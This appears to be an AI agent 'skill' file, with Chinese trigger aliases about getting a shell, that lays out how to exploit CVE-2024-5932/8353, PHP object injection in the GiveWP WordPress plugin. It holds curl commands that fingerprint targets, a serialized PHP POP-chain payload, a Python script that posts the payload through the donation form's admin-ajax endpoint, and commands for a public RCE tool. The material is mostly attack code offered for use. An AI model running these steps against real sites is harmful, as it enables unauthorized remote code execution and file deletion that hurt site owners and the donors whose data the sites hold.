---
name: givewp-php-object-injection-rce
aliases: ["捐赠插件能反序列化", "wp插件反序列化拿shell", "这插件版本能不能打"]
description: "Use when WP GiveWP plugin. Deserialization RCE."
---
# CVE-2024-5932 / CVE-2024-8353 GiveWP PHP Object Injection → RCE

## Overview
WordPress GiveWP plugin < 3.14.2. The `give_title` parameter in donation forms is deserialized without sanitization, enabling PHP Object Injection. Combined with existing POP chains in WordPress core, achieves arbitrary file deletion and RCE.

## Detection
```bash
# Check GiveWP installed
curl -s <TARGET>/wp-content/plugins/give/readme.txt | grep -i 'stable tag'
# Or via REST API
curl -s <TARGET>/wp-json/give-api/v2/ 2>/dev/null | head -c 200
```

## Exploitation

### Step 1: Find donation form
```bash
curl -s <TARGET> | grep -oP 'give-form[^"]*id="\d+"'
# Or: /wp-json/give-api/v2/forms/
```

### Step 2: Craft serialized payload
```php
<?php
// POP chain: WP_Theme -> arbitrary file ops
$payload = 'O:8:"WP_Theme":2:{s:8:"template";s:5:"theme";s:13:"theme_root_uri";s:0:"";}';
// For RCE via Imagick/GD:
$rce_payload = 'O:21:"GiveWP\\Donations\\Models":1:{...}';  // chain-specific
echo base64_encode($payload);
?>
```

### Step 3: Inject via donation form
```python
import requests

TARGET = '<TARGET>'
FORM_ID = '<FORM_ID>'

# CVE-2024-5932: give_title parameter
data = {
    'give-form-id': FORM_ID,
    'give-form-hash': '',
    'give_title': 'O:8:"WP_Theme":2:{...}',  # serialized payload
    'give_first': 'Test',
    'give_last': 'User', 
    'give_email': 'test@test.com',
    'give-amount': '1.00',
    'give-gateway': 'manual',
}

r = requests.post(f'{TARGET}/wp-admin/admin-ajax.php?action=give_process_donation', data=data)
print(r.status_code, r.text[:500])

# CVE-2024-8353: broader injection surface — multiple parameters
# give_first, give_last, give_email also vulnerable
```

### Automated exploit
```bash
# EQSTLab tool:
python3 CVE-2024-5932.py -u <TARGET> --form-id <ID>          # file deletion
python3 CVE-2024-5932-rce.py -u <TARGET> --form-id <ID> -c id  # RCE
```

## Pitfalls
- Payment gateway must accept the form (use 'manual' or 'offline')
- POP chain depends on WP version — test with `phpggc wordpress/rce1`
- CVE-2024-8353 is the expanded surface (more params) of same root cause
- ★77 on GitHub — widely known, likely patched on maintained sites
- Source: EQSTLab/CVE-2024-5932, CVE-2024-8353